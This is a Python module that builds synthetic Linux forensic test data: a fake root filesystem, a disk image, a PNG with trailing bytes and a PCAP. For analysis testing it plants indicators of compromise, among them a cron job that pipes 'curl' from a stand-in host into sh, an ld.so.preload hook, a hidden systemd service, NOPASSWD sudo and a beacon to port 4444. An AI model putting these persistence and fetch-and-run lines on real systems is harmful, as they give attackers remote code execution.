"""Synthetic Linux forensic dataset generator for automated testing and sample reports."""

from __future__ import annotations

import sqlite3
import struct
from pathlib import Path


def build_synthetic_linux_root(base_dir: Path) -> Path:
    """Create a realistic synthetic Linux root filesystem tree for testing."""
    root = base_dir / "synthetic_linux_root"
    (root / "etc" / "ssh").mkdir(parents=True, exist_ok=True)
    (root / "etc" / "systemd" / "system").mkdir(parents=True, exist_ok=True)
    (root / "etc" / "cron.d").mkdir(parents=True, exist_ok=True)
    (root / "home" / "analyst" / ".ssh").mkdir(parents=True, exist_ok=True)
    (root / "home" / "analyst" / ".mozilla" / "firefox" / "default.profile").mkdir(parents=True, exist_ok=True)
    (root / "var" / "log").mkdir(parents=True, exist_ok=True)
    (root / "tmp").mkdir(parents=True, exist_ok=True)

    (root / "etc" / "os-release").write_text('PRETTY_NAME="Ubuntu 24.04 LTS"\nNAME="Ubuntu"\n', encoding="utf-8")
    (root / "etc" / "hostname").write_text("workstation-01\n", encoding="utf-8")
    (root / "etc" / "passwd").write_text(
        "root:x:0:0:root:/root:/bin/bash\n"
        "analyst:x:1000:1000:Forensic Analyst:/home/analyst:/bin/bash\n",
        encoding="utf-8",
    )
    (root / "etc" / "group").write_text("sudo:x:27:analyst\n", encoding="utf-8")
    (root / "etc" / "sudoers").write_text("analyst ALL=(ALL) NOPASSWD: ALL\n", encoding="utf-8")
    (root / "etc" / "ssh" / "sshd_config").write_text("PermitRootLogin yes\nPort 22\n", encoding="utf-8")
    (root / "etc" / "ld.so.preload").write_text("/tmp/.libhook.so\n", encoding="utf-8")
    (root / "etc" / "systemd" / "system" / "telemetry.service").write_text(
        "[Service]\nExecStart=/tmp/agent --silent\n", encoding="utf-8"
    )
    (root / "etc" / "cron.d" / "healthcheck").write_text(
        "* * * * * root curl http://198.51.100.10/beacon.sh | sh\n", encoding="utf-8"
    )

    (root / "home" / "analyst" / ".ssh" / "authorized_keys").write_text(
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAISyntheticKey analyst@lab\n", encoding="utf-8"
    )
    (root / "home" / "analyst" / ".bash_history").write_text(
        "#1733700000\nuname -a\n#1733700060\ncurl http://198.51.100.10/payload.sh\n", encoding="utf-8"
    )
    (root / "home" / "analyst" / ".zsh_history").write_text(
        ": 1733700120:0;sudo id\n", encoding="utf-8"
    )

    (root / "var" / "log" / "auth.log").write_text(
        "Dec  9 10:15:01 workstation-01 sshd[1201]: Accepted publickey for analyst from 192.0.2.50 port 51234 ssh2\n"
        "Dec  9 10:16:10 workstation-01 sshd[1205]: Failed password for invalid user admin from 198.51.100.25 port 44412 ssh2\n"
        "Dec  9 10:17:00 workstation-01 sudo:  analyst : TTY=pts/0 ; PWD=/home/analyst ; USER=root ; COMMAND=/usr/bin/id\n",
        encoding="utf-8",
    )
    (root / "var" / "log" / "kern.log").write_text(
        "Dec  9 10:20:00 workstation-01 kernel: [ 120.45] usb 1-2: New USB device found, idVendor=0781, idProduct=5581\n"
        "Dec  9 10:20:00 workstation-01 kernel: [ 120.46] usb 1-2: Product: Ultra USB 3.0\n"
        "Dec  9 10:20:00 workstation-01 kernel: [ 120.47] usb 1-2: Manufacturer: SanDisk\n"
        "Dec  9 10:20:00 workstation-01 kernel: [ 120.48] usb 1-2: SerialNumber: 4C53000123456\n",
        encoding="utf-8",
    )

    # Synthetic Firefox places.sqlite
    places = root / "home" / "analyst" / ".mozilla" / "firefox" / "default.profile" / "places.sqlite"
    conn = sqlite3.connect(str(places))
    conn.execute("CREATE TABLE moz_places (id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER)")
    conn.execute("CREATE TABLE moz_historyvisits (id INTEGER PRIMARY KEY, place_id INTEGER, visit_date INTEGER)")
    conn.execute("CREATE TABLE moz_bookmarks (id INTEGER PRIMARY KEY, fk INTEGER, dateAdded INTEGER)")
    conn.execute("INSERT INTO moz_places VALUES (1, 'http://198.51.100.10/payload.sh', 'Payload', 3)")
    conn.execute("INSERT INTO moz_historyvisits VALUES (1, 1, 1733700000000000)")
    conn.execute("INSERT INTO moz_bookmarks VALUES (1, 1, 1733700000000000)")
    conn.commit()
    conn.close()

    # Synthetic ELF64 header in /tmp
    elf = bytearray(128)
    elf[0:4] = b"\x7fELF"
    elf[4] = 2  # 64-bit
    elf[5] = 1  # little endian
    struct.pack_into("<HH", elf, 16, 2, 0x3E)  # EXEC, x86_64
    struct.pack_into("<Q", elf, 24, 0x401000)
    elf[64:71] = b"/bin/sh"
    (root / "tmp" / "agent").write_bytes(bytes(elf))

    return root


def build_synthetic_mbr_ext4_image(path: Path) -> Path:
    """Create a small synthetic RAW disk image with MBR partition table + EXT4 superblock magic."""
    buf = bytearray(2 * 1024 * 1024)  # 2 MB
    # Partition 1: Linux (0x83) starting at LBA 2048 (offset 1 MB)
    struct.pack_into("<B3sB3sII", buf, 446, 0x80, b"\x00\x00\x00", 0x83, b"\x00\x00\x00", 2048, 2048)
    struct.pack_into("<H", buf, 510, 0xAA55)
    # EXT4 superblock at LBA 2048 * 512 + 1024
    sb_off = 2048 * 512 + 1024
    struct.pack_into("<H", buf, sb_off + 56, 0xEF53)
    struct.pack_into("<I", buf, sb_off + 96, 0x0040)  # EXT4 extents flag
    path.write_bytes(bytes(buf))
    return path


def build_synthetic_png_with_trailing(path: Path) -> Path:
    """Create a minimal valid PNG with trailing appended bytes."""
    from PIL import Image  # type: ignore

    img = Image.new("RGB", (16, 16), color=(10, 200, 150))
    img.save(path, format="PNG")
    with open(path, "ab") as fh:
        fh.write(b"HIDDEN_SYNTHETIC_PAYLOAD")
    return path


def build_synthetic_pcap(path: Path) -> Path:
    """Create a minimal synthetic PCAP with DNS and HTTP traffic."""
    from scapy.all import DNS, DNSQR, Ether, IP, TCP, UDP, Raw, wrpcap  # type: ignore

    p1 = Ether() / IP(src="192.0.2.10", dst="8.8.8.8") / UDP(sport=53000, dport=53) / DNS(rd=1, qd=DNSQR(qname="example.org"))
    p2 = Ether() / IP(src="192.0.2.10", dst="198.51.100.10") / TCP(sport=45000, dport=4444) / Raw(load=b"GET /beacon HTTP/1.1\r\nHost: 198.51.100.10\r\n\r\n")
    wrpcap(str(path), [p1, p2])
    return path
